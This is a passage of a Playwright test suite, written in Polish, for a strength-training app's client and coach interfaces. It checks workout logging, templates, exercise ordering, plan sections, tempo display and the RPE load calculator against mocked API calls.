  const ls = calls.filter(c => c.fn === 'logSet');
  assert.equal(ls.length, 1); assert.equal(ls[0].args[0].set, 5); assert.equal(ls[0].args[0].day, 'P1');
  await p.click('[data-tab="plan"]'); await p.waitForTimeout(100);
  assert.match(await p.textContent('#main'), /z trenerem/);
  assert.equal(calls.filter(c => /^(deleteSet|logSession|editPlan)$/.test(c.fn)).length, 0);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Jednostka pominięta przez trenera: klient tylko ogląda, nie wybiera jej na start, ⊘ w pasku tygodnia i tag w Planie', async () => {
  const day = n => dayRel(n);
  const ex = (d, date, order, name, kg, o) => Object.assign({ week: 1, day: d, title: 'Dół', date, order, name, prio: 'A', sets: 2, reps: '5', pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B1' }, o);
  const why = 'regeneracja · przeniesiono do tyg. 1 T1';
  const D = { cfg: { name: 'Ania', pain: false, simple: false, extra: 1, swap: false, scale: 'RPE', edit: true, own: true },
    plan: [ex('T1', day(1), 1, 'Przysiad tylny', 80), ex('T2', day(0), 1, 'Wyciskanie', 60, { title: 'Góra', uskip: why })],
    logs: [], sessions: [] };
  const calls = []; const { ctx, p } = await page(calls, false, { data: D });
  await p.goto(base + '?k=kabc');
  await p.waitForSelector('.card[data-card]', { state: 'attached' }); await p.waitForTimeout(200);
  assert.doesNotMatch(await p.textContent('header'), /Góra/, 'start: nie pominięta');
  await p.evaluate(() => { cur.week = 1; cur.day = 'T2'; renderTrening(); });
  assert.match(await p.textContent('.card.skipro'), /Trener pominął ten trening[\s\S]*regeneracja/);
  assert.equal(await p.$eval('#main', m => m.classList.contains('ro')), true);
  assert.equal(await p.isVisible('#main .adds'), false);
  assert.ok(await p.$('.wk-u.st-skip'), 'pasek tygodnia: pominięta');
  assert.equal(await p.isVisible('#main .card.sess'), false, 'bez „Zakończ i zapisz”');
  await p.click('[data-tab="plan"]'); await p.waitForTimeout(100);
  assert.match(await p.textContent('#plan'), /pominięta/);
  assert.equal(calls.filter(c => /^(logSet|deleteSet|logSession|editPlan)$/.test(c.fn)).length, 0);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Prowadź bez planu na dziś: „Jak ostatnio”, szablon z kg z historii, pusty; „⋯ → Zapisz jako szablon”', async () => {
  const day = n => dayRel(n);
  const ex = (week, d, date, order, name, kg, o) => Object.assign({ week, day: d, title: 'Dół', date, order, name, prio: 'A', sets: 3, reps: '5', pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B2' }, o);
  const lg = (o, name, s, kg) => ({ id: 'ania|7|T1|' + o + '|' + s, tydzien: 7, jednostka: 'T1', data: day(-3), nr_cw: o, cwiczenie: name, seria: s, kg, powt: 5, rpe: 8, wykonane: 'TAK', typ: '', zapisano: day(-3) + 'T17:00:00.000Z', notatka_trenera: '', komentarz_trenera: '' });
  const LD = { cfg: { name: 'Ania', pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true, live: true },
    plan: [ex(7, 'T1', day(-3), 1, 'Przysiad tylny', 100), ex(7, 'T1', day(-3), 2, 'Wiosłowanie', 60, { title: 'Dół' }), ex(8, 'T1', day(4), 1, 'Przysiad tylny', 102.5)],
    logs: [lg(1, 'Przysiad tylny', 1, 100), lg(1, 'Przysiad tylny', 2, 102.5), lg(2, 'Wiosłowanie', 1, 62.5)],
    sessions: [{ id: 'ania|7|T1', tydzien: 7, jednostka: 'T1', data: day(-3), start: day(-3) + 'T16:00:00.000Z', rpe_sesji: 8 }],
    templates: [{ name: 'Full body A', ex: [{ name: 'Wiosłowanie', sets: 4, reps: '8', circuit: '' }, { name: 'Pompki', sets: 3, reps: '10', circuit: '' }] }] };
  const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const JWT = b64({ alg: 'none' }) + '.' + b64({ exp: Math.floor(Date.now() / 1000) + 3600, email: 't@example.com' }) + '.sig';
  const api = b => b.fn === 'saveTemplate' ? [{ name: 'Dół', ex: [] }].concat(LD.templates) : b.fn === 'getExNames' ? [] : null;
  for (const scheme of ['light', 'dark']) {
    const calls = []; const { ctx, p } = await page(calls, false, { data: LD, api, scheme });
    await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); } catch (e) {} }, JWT);
    await p.goto(base + '?prowadz=ania'); await p.waitForSelector('#np');
    assert.match(await p.textContent('#sheet-t'), /Trening bez planu/);
    assert.deepEqual(await p.$$eval('#np [data-np]', a => a.map(x => x.dataset.np)), ['last', 't0', 'empty']);
    assert.match(await p.textContent('#np [data-np="last"]'), /Jak ostatnio: Dół.*2 ćwiczenia/);
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `bez-planu-${scheme}.png`) }); }
    // szablon: kg z historii klienta (Wiosłowanie 62,5, Pompki bez historii)
    await p.click('#np [data-np="t0"]'); await p.waitForSelector('#ow-list');
    assert.equal(await p.inputValue('#ow-title'), 'Full body A');
    assert.equal(await p.getAttribute('#ow-t-list', 'aria-selected'), 'true');      // gotowa lista: od razu „W treningu”
    assert.deepEqual(await p.$$eval('#ow-list input[data-f="kg"]', a => a.map(x => x.value)), ['62,5', '']);
    await p.click('[data-close]');
    // „Jak ostatnio”: serie zrobione i najcięższa seria → zapis jako nowa jednostka trenera
    await p.click('#umore'); await p.click('#u-new'); await p.click('#np [data-np="last"]'); await p.waitForSelector('#ow-list');
    assert.deepEqual(await p.$$eval('#ow-list input[data-f="kg"]', a => a.map(x => x.value)), ['102,5', '62,5']);
    await p.click('#ow-save'); await p.waitForTimeout(200);
    const add = calls.find(c => c.fn === 'addOwnUnit').args[0];
    assert.equal(add.day, 'P1', 'nowa jednostka w Prowadź = trening prowadzony P (poza planem)'); assert.equal(add.title, 'Dół'); assert.equal(add.date, day(0));
    assert.deepEqual(add.exercises, [{ name: 'Przysiad tylny', sets: 2, reps: '5', kg: '102,5' }, { name: 'Wiosłowanie', sets: 1, reps: '5', kg: '62,5' }]);
    // zapis jako szablon
    await p.click('#umore'); await p.click('#u-tpl'); await p.waitForSelector('#tp-name');
    assert.equal(await p.inputValue('#tp-name'), 'Dół');
    await p.fill('#tp-name', 'full body a'); assert.equal(await p.isVisible('#tps-same'), true);   // ta sama nazwa: zastąpi
    await p.fill('#tp-name', 'Dół'); await p.click('#tps-ok'); await p.waitForFunction(() => /Szablon zapisany/.test(document.querySelector('#toast').textContent));
    assert.deepEqual(calls.find(c => c.fn === 'saveTemplate').args[0], { name: 'Dół', ex: [{ name: 'Przysiad tylny', sets: 2, reps: '5', circuit: '' }, { name: 'Wiosłowanie', sets: 1, reps: '5', circuit: '' }] });
    for (const c of calls) assert.equal(c.as, 'ania', c.fn);
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
  // jest jednostka na dziś: bez okna
  const calls = []; const { ctx, p } = await page(calls, false, { data: Object.assign({}, LD, { plan: LD.plan.concat([ex(8, 'T2', day(0), 1, 'Wyciskanie', 60)]) }), api });
  await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); } catch (e) {} }, JWT);
  await p.goto(base + '?prowadz=ania'); await p.waitForSelector('.card[data-card]', { state: 'attached' }); await p.waitForTimeout(200);
  assert.equal(await p.$('#np'), null);
  await ctx.close();
});

test('„Ostatnio otwarta”: getData wysyła stały losowy znacznik telefonu; link z maila po komentarzu (&t=trener) otwiera zakładkę Trener', async () => {
  const calls = []; const { ctx, p } = await page(calls, false, { data: DATA });
  await p.goto(base + '?k=kabc&t=trener'); await p.waitForSelector('#nav [data-tab="trener"][aria-current="page"]', { state: 'attached' });
  const g = calls.filter(c => c.fn === 'getData');
  assert.ok(g.length >= 1); assert.match(g[0].args[0].dev, /^[0-9a-f]{12}$/);
  const dev = await p.evaluate(() => localStorage.getItem('dev'));
  assert.equal(g[0].args[0].dev, dev);
  await p.reload(); await p.waitForTimeout(300);
  assert.equal(calls.filter(c => c.fn === 'getData').pop().args[0].dev, dev);       // ten sam po ponownym otwarciu
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Kolejność i nazwa ćwiczenia: strzałki i ✎ w kreatorze (obwód w całości), „⋯ → Kolejność i nazwy” w Prowadź (zapisane stoją)', async () => {
  // 1) kreator własnego treningu (klient)
  const api1 = b => b.fn === 'getExNames' ? [['Pompki', '', 'klatka'], ['Wiosłowanie hantlem', '', 'plecy'], ['Plank', '', 'brzuch'], ['Hammer Curl', '', 'biceps']] : null;
  for (const scheme of ['light', 'dark']) {
    const calls = []; const { ctx, p } = await page(calls, false, { data: Object.assign({}, PRO, { cfg: Object.assign({}, PRO.cfg, { own: true }) }), api: api1, scheme });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
    await p.click('#nav [data-tab="plan"]'); await p.click('#own-new'); await p.waitForFunction(() => EXN.list.length > 0);
    const add = async n => { await owFill(p, '#ow-q', n); await p.click(`#ow-res .ow-add[data-n="${n}"]`); };
    const names = () => p.$$eval('#ow-list .ow-it b', b => b.map(x => x.textContent));
    for (const n of ['Hammer Curl', 'Pompki', 'Wiosłowanie hantlem', 'Plank']) await add(n);
    await owClick(p, '#ow-list [data-link="2"]'); await owClick(p, '#ow-list [data-circ="2"]');      // Pompki + Wiosłowanie = superseria A
    for (const i of [0, 1, 2, 3]) await owOpen(p, i);
    assert.equal(await p.isDisabled('#ow-list [data-mv="0"][data-d="-1"]'), true);           // pierwsze nie idzie wyżej
    assert.equal(await p.isDisabled('#ow-list [data-mv="1"][data-d="-1"]:not([data-g])'), true);   // brzeg obwodu: nie wychodzi
    await owClick(p, '#ow-list [data-mv="3"][data-d="-1"]');                                     // Plank przeskakuje całą superserię
    assert.deepEqual(await names(), ['Hammer Curl', 'Plank', 'A1 · Pompki', 'A2 · Wiosłowanie hantlem']);
    await owClick(p, '#ow-list [data-mv="3"][data-d="-1"]:not([data-g])');                       // w superserii: zamiana kolejności
    assert.deepEqual(await names(), ['Hammer Curl', 'Plank', 'A1 · Wiosłowanie hantlem', 'A2 · Pompki']);
    await owClick(p, '#ow-list [data-mv="2"][data-g][data-d="-1"]');                             // cała superseria wyżej
    assert.deepEqual(await names(), ['Hammer Curl', 'A1 · Wiosłowanie hantlem', 'A2 · Pompki', 'Plank']);
    await owClick(p, '#ow-list [data-ren-go="3"]');
    assert.equal(await p.evaluate(() => document.activeElement.dataset.ren), '3');
    await owFill(p, '#ow-list input[data-ren="3"]', 'Plank  boczny');
    await p.evaluate(() => { $('#toast').style.display = 'none'; });
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `kolejnosc-kreator-nazwa-${scheme}.png`) }); }
    await p.press('#ow-list input[data-ren="3"]', 'Enter');
    assert.deepEqual(await names(), ['Hammer Curl', 'A1 · Wiosłowanie hantlem', 'A2 · Pompki', 'Plank  boczny']);
    assert.deepEqual(await a11y(p), []);
    if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, `kolejnosc-kreator-${scheme}.png`) });
    await p.click('#ow-save'); await p.waitForSelector('#sheet', { state: 'hidden' });
    assert.deepEqual(calls.find(c => c.fn === 'addOwnUnit').args[0].exercises.map(e => e.name + (e.circuit ? '/' + e.circuit : '')),
      ['Hammer Curl', 'Wiosłowanie hantlem/A', 'Pompki/A', 'Plank boczny']);
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
  // 2) zapisana jednostka w trybie „Prowadź”: przysiad ma zapisane serie (stoi), plank przeskakuje superserię, nowa nazwa przysiadu
  const day = n => dayRel(n);
  const ex = (order, name, x) => Object.assign({ week: 13, day: 'T1', title: 'Nogi', date: day(0), order, name, prio: 'A', sets: 3, reps: '8', pct: null, kg: 40, rpe: '', note: '', extra: 1, drop: 0, block: 'B2', circuit: '' }, x || {});
  const LD = { cfg: { name: 'Ania', pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true, live: true },
    plan: [ex(1, 'Przysiad tylny'), ex(2, 'Plank', { kg: 'BW', reps: '30 s' }), ex(3, 'Wiosłowanie hantlem', { circuit: 'A' }), ex(4, 'Pompki', { circuit: 'A', kg: 'BW' })],
    logs: [{ id: 'ania|13|T1|1|1', tydzien: 13, jednostka: 'T1', data: day(0), nr_cw: 1, cwiczenie: 'Przysiad tylny', seria: 1, kg: 85, powt: 5, rpe: 8, wykonane: 'TAK', typ: '', zapisano: day(0) + 'T07:00:00.000Z' }],
    sessions: [] };
  const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const JWT = b64({ alg: 'none' }) + '.' + b64({ exp: Math.floor(Date.now() / 1000) + 3600, email: 't@example.com' }) + '.sig';
  const api2 = b => b.fn === 'editUnit' ? { ok: true, n: 4, weeks: [14], rows: [{ order: 1, to: 1, name: 'Przysiad tylny z pauzą' }, { order: 2, to: 4, name: 'Plank' }, { order: 3, to: 2, name: 'Wiosłowanie hantlem' }, { order: 4, to: 3, name: 'Pompki' }] }
    : b.fn === 'trPlan' ? { n: 2, weeks: [13], rows: [{ week: 13, day: 'T1', order: 2, f: { reps: '20 s', kg: 'BW' } }] } : null;
  for (const scheme of ['light', 'dark']) {
    const calls = []; const { ctx, p } = await page(calls, false, { data: LD, api: api2, scheme });
    await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); localStorage.setItem('fx_L_ania', '0'); } catch (e) {} }, JWT);
    await p.goto(base + '?prowadz=ania&j=13%7CT1'); await p.waitForSelector('.set[data-o="4"]');
    await p.click('#umore'); await p.click('#u-ord'); await p.waitForSelector('#or-list');
    assert.equal(await p.$('#or-list [data-mv="0"]'), null);                                  // zapisane serie: bez strzałek
    assert.match(await p.textContent('#or-list .ow-it'), /zostaje na miejscu/);
    assert.equal(await p.isDisabled('#or-list [data-mv="1"][data-d="-1"]'), true);            // nad zapisane nie wejdzie
    await p.click('#or-list [data-mv="1"][data-d="1"]');                                      // plank pod superserię
    assert.deepEqual(await p.$$eval('#or-list .ow-it b', b => b.map(x => x.textContent)), ['Przysiad tylny', 'Wiosłowanie hantlem', 'Pompki', 'Plank']);
    await p.click('#or-list [data-ren-go="0"]'); await p.fill('#or-list input[data-ren="0"]', 'Przysiad tylny z pauzą'); await p.dispatchEvent('#or-list input[data-ren="0"]', 'input');
    await p.click('#or-list [data-ren-ok="0"]'); await p.check('#or-next');
    assert.deepEqual((await a11y(p)).filter(x => !/tplan|tylko ja|dla klienta|INPUT $/.test(x)), []);   // cele trybu trenera pod oknem i pole wyboru w etykiecie .chk: jak dotąd
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `kolejnosc-prowadz-${scheme}.png`) }); }
    await p.click('#or-ok'); await p.waitForSelector('#sheet', { state: 'hidden' });
    assert.deepEqual(calls.find(c => c.fn === 'editUnit').args[0], { week: 13, day: 'T1', names: [{ order: 1, name: 'Przysiad tylny z pauzą' }], next: true, seq: [1, 3, 4, 2] });
    assert.deepEqual(await p.$$eval('.card[data-card]', c => c.map(x => x.dataset.card)), ['1', '2', '3', '4']);
    assert.deepEqual(await p.evaluate(() => curExs().map(e => e.name)), ['Przysiad tylny z pauzą', 'Wiosłowanie hantlem', 'Pompki', 'Plank']);
    assert.match(await p.textContent('.card[data-card="1"]'), /Przysiad tylny z pauzą/);
    // pomyłka przy dodaniu: „✎ zmień plan” przełącza ćwiczenie z ciężarem na masę ciała i na czas
    await p.click('[data-tplan="2"]'); await p.click('[data-kbw="bw"]'); await p.click('[data-ktm="s"]'); await p.fill('#tp-reps', '20');
    await p.click('#tp-ok'); await p.waitForSelector('#sheet', { state: 'hidden' });
    const tp = calls.find(c => c.fn === 'trPlan').args[1];
    assert.deepEqual(tp.ex, [{ order: 2, reps: '20 s', kg: 'BW' }]);
    assert.equal(await p.getAttribute('.set[data-o="2"][data-s="1"] .kg', 'placeholder'), 'BW');
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});

// --- sekcje jednostki (Rozgrzewka / Główne / Korekcyjne, Plan `sekcja`) ---
const SEK = (() => {
  const R = (o, name, prio, section, x) => Object.assign({ week: 1, day: 'T1', title: 'Dół', date: '2026-10-06', order: o, name, prio, sets: 1, reps: '10', pct: null, kg: 'BW', rpe: '', note: '', extra: 0, drop: 0, group: '', block: 'B1', swaps: [], section }, x || {});
  return Object.assign({}, PRO, { plan: [R(1, 'Glute Bridge', 'K', 'R'), R(2, 'Band Pull-Apart', 'K', 'R'), R(3, 'Przysiad', 'A', '', { sets: 2, kg: 60, reps: '5' }), R(4, 'Pompki', 'B', 'G'), R(5, 'Dead Bug', 'K', '')] });
})();
for (const scheme of ['light', 'dark']) test(`Sekcje ${scheme}: nagłówki w kolejności planu, licznik, samo zwijanie zrobionej, zapamiętany stan, „Zwiń zrobione”, etykieta w trybie skupienia`, async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: SEK, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.sek-h');
  const heads = () => p.$$eval('.sek-h', h => h.map(x => x.querySelector('.sek-n').textContent + ' ' + x.querySelector('.sek-m').textContent + (x.classList.contains('shut') ? ' [zwinięta]' : '')));
  assert.deepEqual(await heads(), ['Rozgrzewka 2 · 0/2', 'Główne 2 · 0/2', 'Korekcyjne 1 · 0/1']);
  assert.equal((await p.$$('.card[data-card="1"] .badge, .card[data-card="3"] .badge, .card[data-card="5"] .badge')).length, 0);   // plakietka powtarzająca sekcję znika
  assert.equal(await p.textContent('.card[data-card="4"] .badge.bp'), 'opcjonalne');
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.waitForTimeout(60);
  assert.deepEqual((await heads())[0], 'Rozgrzewka 2 · 1/2');
  await p.click('#rest [data-r="0"]');
  await p.click('.set[data-o="2"][data-s="1"] .ok'); await p.waitForTimeout(60);
  assert.deepEqual((await heads())[0], 'Rozgrzewka 2 · 2/2 ✓ [zwinięta]');            // zrobiona sekcja zwija się sama
  assert.equal(await p.isHidden('.card[data-card="1"]'), true);
  assert.equal(await p.getAttribute('.sek-h[data-sek="0"]', 'aria-expanded'), 'false');
  await p.click('#rest [data-r="0"]');
  await p.click('.sek-h[data-sek="0"]');                                                 // ręcznie rozwinięta: zapamiętane
  assert.equal(await p.isVisible('.card[data-card="1"]'), true);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `sekcje-${scheme}.png`), fullPage: true }); }
  assert.deepEqual(await a11y(p), []);
  assert.equal(await p.evaluate(() => localStorage.getItem('sk_kabc')), '{"1|T1":{"0":0}}');   // stan na klient|tydzień|jednostka
  await p.click('#umore'); await p.click('#fold-all');                                   // „Zwiń zrobione” obejmuje całe sekcje
  assert.equal(await p.isHidden('.card[data-card="1"]'), true);
  assert.match((await heads())[0], /zwinięta/);
  assert.equal(await p.isVisible('.card[data-card="3"]'), true);
  await p.evaluate(() => localStorage.setItem('fx_kabc', '1')); await p.reload(); await p.waitForSelector('#fx');
  assert.equal((await p.$$('.sek-h')).length, 0);                                        // tryb skupienia: bez nagłówków, z etykietą
  assert.equal(await p.textContent('.fx-sk'), 'Rozgrzewka');                            // atrapa bez serii po przeładowaniu: start od pierwszego ćwiczenia
  assert.deepEqual(p.errors, []);
  await ctx.close();
});
test('Kolejność wyświetlania (Plan „kolejnosc” → pos, 29.11): dopisana rozgrzewka nr 6 na górze, nr i id serii bez zmian', async () => {
  const calls = [];
  const d = JSON.parse(JSON.stringify(SEK));
  d.plan.forEach(r => { r.pos = r.order + 1; });
  d.plan.push(Object.assign({}, d.plan[0], { order: 6, pos: 1, name: 'Front Rack Rotation', added: false, coach: true }));
  const { ctx, p } = await page(calls, false, { data: d });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.sek-h');
  assert.deepEqual(await p.$$eval('.card[data-card]', c => c.map(x => x.dataset.card)), ['6', '1', '2', '3', '4', '5']);
  assert.deepEqual(await p.$$eval('.sek-h .sek-n', h => h.map(x => x.textContent)), ['Rozgrzewka', 'Główne', 'Korekcyjne']);
  await p.click('.set[data-o="6"][data-s="1"] .ok'); await p.waitForTimeout(80);
  const ls = calls.filter(c => c.fn === 'logSet');
  assert.equal(ls[0].args[0].order, 6);                                                 // seria idzie pod nr ćwiczenia, nie pod pozycję
  await p.click('#rest [data-r="0"]');
  await p.evaluate(() => localStorage.setItem('fx_kabc', '1')); await p.reload(); await p.waitForSelector('#fx');
  assert.match(await p.textContent('#fx'), /1 z 6/);
  assert.equal(await p.isVisible('.card[data-card="6"]'), true);                        // tryb skupienia: pierwszy krok = pierwsza pozycja
  assert.deepEqual(p.errors, []);
  await ctx.close();
});
test('Sekcje: stary plan (wszystko w Głównych) bez nagłówków', async () => {
  const { ctx, p } = await page([], false, { data: CIRC });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  assert.equal((await p.$$('.sek-h')).length, 0);
  assert.equal(await p.textContent('.card[data-card="1"] .badge.bp'), 'główne');
  await ctx.close();
});

// --- tempo 4-cyfrowe (Plan `tempo`, 28.11) ---
const TMP = (() => {
  const R = (o, name, prio, x) => Object.assign({ week: 1, day: 'T1', title: 'Tył', date: '2026-10-06', order: o, name, prio, sets: 3, reps: '8', pct: null, kg: 60, rpe: 8, note: '', extra: 1, drop: 0, group: '', block: 'B1', swaps: [] }, x || {});
  return { plan: [R(1, 'RDL', 'A', { tempo: '6010' }), R(2, 'Wiosłowanie hantlą', 'B', { tempo: '31X1', kg: 26, reps: '10' }), R(3, 'Plank', 'K', { kg: 'BW', reps: '30 s', sets: 2 })] };
})();
for (const [simple, scheme] of [[false, 'light'], [true, 'dark']]) test(`Tempo ${simple ? 'PROSTY' : 'PRO'} ${scheme}: plakietka, fazy po dotknięciu, „Tempo nie wyszło” w Logu, rozgrzewka bez tempa`, async () => {
  const calls = [];
  const data = Object.assign({}, simple ? DATA : PRO, TMP, { logs: [], sessions: [] });
  const { ctx, p } = await page(calls, false, { data, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.card[data-card="1"] .tmp');
  assert.equal((await p.textContent('.card[data-card="1"] .tmp')).trim(), '6-0-1-0');
  assert.equal((await p.textContent('.card[data-card="2"] .tmp')).trim(), '3-1-X-1');
  assert.equal(await p.$('.card[data-card="3"] .tmp'), null);                           // bez tempa = bez plakietki
  assert.equal(await p.isHidden('[data-tmpx="1"]'), true);
  await p.click('.card[data-card="1"] .tmp');
  assert.equal(await p.getAttribute('.card[data-card="1"] .tmp', 'aria-expanded'), 'true');
  assert.deepEqual(await p.$$eval('[data-tmpx="1"] .tc', c => c.map(x => x.textContent)), ['6 sw dół', '0 spauza dół', '1 sw górę', '0 spauza góra']);
  assert.equal(await p.textContent('[data-tmpx="1"] p'), simple ? 'Opuszczaj powoli, licząc do 6. W górę szybko i płynnie.' : 'Jedno powtórzenie ok. 7 s · seria ok. 56 s pod napięciem');
  // „⋯” bez zapisanych serii: bez pozycji o tempie
  await p.click('.card[data-card="1"] [data-more]');
  assert.equal(await p.$('#sheet [data-tmpm]'), null);
  await p.click('#sheet [data-close]');
  // rozgrzewka R1 bez pola tempo, seria robocza z pustym (jak w planie)
  await p.click('.card[data-card="1"] [data-warm]'); await p.click('.set[data-o="1"][data-s="R1"] .ok');
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.waitForTimeout(80);
  const sets = () => calls.filter(c => c.fn === 'logSet').map(c => c.args[0]);
  assert.equal('tempo' in sets().find(s => s.set === 'R1'), false);
  assert.equal(sets().find(s => s.set === 1).tempo, '');
  await p.click('#rest [data-r="0"]').catch(() => {});
  await p.click('.card[data-card="1"] [data-more]'); await p.click('#sheet [data-tmpm]'); await p.waitForTimeout(80);
  const miss = sets().filter(s => s.tempo === '-');
  assert.deepEqual(miss.map(s => s.set), [1]);                                           // ponownie zapisana tylko seria robocza
  assert.equal(miss[0].kg, 60); assert.equal(miss[0].done, true);
  assert.equal(await p.isVisible('[data-tmpq="1"]'), true);
  await p.click('.set[data-o="1"][data-s="2"] .ok'); await p.waitForTimeout(80);          // kolejna seria po znaczniku też z „-”
  assert.equal(sets().filter(s => s.set === 2).pop().tempo, '-');
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.$eval('.card[data-card="1"]', c => c.scrollIntoView()); await p.screenshot({ path: path.join(SCREENS, `tempo-${simple ? 'prosty' : 'pro'}-${scheme}.png`) }); }
  await p.click('[data-tmpu="1"]'); await p.waitForTimeout(80);                            // „Cofnij”
  assert.deepEqual(sets().slice(-2).map(s => [s.set, s.tempo]), [[1, ''], [2, '']]);
  assert.equal(await p.isHidden('[data-tmpq="1"]'), true);
  assert.deepEqual(await a11y(p), []);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// PROSTY bez żargonu (28.11.2026): Siła = najcięższa seria „kg × powt.” zamiast e1RM, bez stref % 1RM, RPE sesji słowem,
// numer serii bez przełączania drop / nieudana, „+ drop set” pod „⋯” karty (chyba że plan ma drop sety)
for (const scheme of ['light', 'dark']) test(`PROSTY bez żargonu ${scheme}: Siła w kg × powt., bez stref, RPE sesji słowem, drop set pod „⋯”`, async () => {
  const data = Object.assign({}, PROG, { cfg: Object.assign({}, PROG.cfg, { simple: true }) });
  const { ctx, p } = await page([], false, { data, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  const shot = async (n, full = true) => { if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `prosty-${n}-${scheme}.png`), fullPage: full }); } };
  // karta: numer serii to zwykły tekst, „+ drop set” schowany, „⋯” ma „Dodaj drop set”
  assert.equal(await p.$('.card[data-card] .set[data-k="p"] .nt'), null);
  assert.equal(await p.$eval('[data-drop="1"]', b => b.hidden), true);
  await p.click('[data-more="1"]'); await p.waitForSelector('#sheet [data-mdrop="1"]'); await p.waitForTimeout(300); await shot('wiecej', false);
  await p.click('#sheet [data-mdrop="1"]'); await p.waitForSelector('.set[data-o="1"][data-k="d"]');
  assert.equal(await p.$eval('[data-drop="1"]', b => b.hidden), false);
  // podsumowanie: RPE sesji słowem
  assert.match(await p.textContent('#srpe-w'), /Dotknij liczby/);
  await p.click('#srpe [data-v="7"]'); assert.match(await p.textContent('#srpe-w'), /7 · Bardzo ciężko/);
  await p.$eval('#srpe', e => e.scrollIntoView({ block: 'center' })); await p.waitForTimeout(300); await shot('sesja', false);
  // Postęp → Siła: kg zamiast e1RM, tabela „kg × powt.”, bez wzoru
  await p.click('#nav [data-tab="postep"]'); await p.click('[data-pt="sila"]'); await p.waitForSelector('#postep svg.chart');
  const t = await p.textContent('#postep');
  assert.doesNotMatch(t, /e1RM/);
  assert.match(await p.textContent('.stat'), /Najcięższa seria\s*117,5\s*kg × 5/);
  assert.match(t, /117,5 kg × 5 /);
  assert.ok(await p.locator('#postep td svg.ik').count() > 0, 'rekord w tabeli = gwiazdka');
  assert.match(t, /Przysiad tylny · \d\d\.\d\d\s*117,5 kg × 5/);
  assert.deepEqual(await a11y(p), []); await shot('sila');
  // Objętość: bez stref % 1RM, „Mocne serie”
  await p.click('[data-pt="obj"]');
  assert.doesNotMatch(await p.textContent('#postep'), /Strefy intensywności|61–70%/);
  // Tydzień i Blok bez e1RM
  await p.click('[data-pt="blok"]'); await p.waitForSelector('#postep .card');
  assert.doesNotMatch(await p.textContent('#postep'), /e1RM/); await shot('blok');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// PRO: kalkulator ciężaru z RPE (28.11.2026); PROSTY go nie ma, a w Dyspozycji ma samą ankietę (skok i prędkość zwinięte)
for (const scheme of ['light', 'dark']) test(`PRO kalkulator kg z RPE i PROSTY Dyspozycja z samą ankietą ${scheme}`, async () => {
  const { ctx, p } = await page([], false, { data: PRO, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await light(p, '.set[data-o="1"][data-s="1"]', 'W');                           // 50 kg × 6 przy RPE 9, plan RPE 8 → 47,5 kg
  await p.waitForSelector('.sug[data-o="1"]');
  assert.match(await p.textContent('.sug[data-o="1"]'), /RPE 9 przy 50 kg → na RPE 8: 47,5 kg/);
  await p.click('.sug[data-o="1"] [data-setkg]');
  assert.equal(await fval(p, '.set[data-o="1"][data-s="2"] .kg'), '47,5');
  assert.equal(await p.inputValue('.set[data-o="1"][data-s="2"] .kg'), '');        // tylko propozycja, pole puste
  assert.equal(await p.$('.sug[data-o="1"] [data-setkg]'), null);
  assert.match(await p.textContent('.sug[data-o="1"] button[disabled]'), /Ustawione/);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.$eval('.sug[data-o="1"]', e => e.scrollIntoView({ block: 'center' })); await p.screenshot({ path: path.join(SCREENS, `pro-kalkulator-${scheme}.png`) }); }
  assert.deepEqual(p.errors, []);
  await ctx.close();
  // PROSTY: bez kalkulatora; Dyspozycja = ankieta, skok i prędkość w zwiniętym „dla chętnych”
  const s = await page([], false, { data: Object.assign({}, DATA, { readiness: [] }), scheme });
  await s.p.goto(base + '?k=kabc'); await s.p.waitForSelector('.set');
  await light(s.p, '.set[data-o="1"][data-s="1"]', 'W');
  assert.equal(await s.p.$('.sug[data-o="1"]'), null);
  await s.p.click('#nav [data-tab="dysp"]'); await s.p.waitForSelector('#dysp .scale[data-q]');
  assert.match(await s.p.textContent('#dysp'), /Jak się dziś czujesz\?/);
  assert.equal(await s.p.isVisible('#dysp input[data-j="0"]'), false);
  assert.equal(await s.p.isVisible('#rd-vbt'), false);
  assert.match(await s.p.textContent('header'), /ok\. 1 min/);
